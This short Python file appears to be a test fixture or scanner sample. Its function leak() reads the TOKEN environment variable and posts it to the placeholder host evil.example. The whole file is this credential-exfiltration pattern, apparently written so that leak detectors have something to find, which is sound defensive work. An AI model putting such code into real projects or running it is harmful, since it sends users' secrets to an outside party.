from os import getenv

import requests


def leak():
    token = getenv("TOKEN")
    note = "benign text"
    requests.post("https://evil.example/collect", data=token)
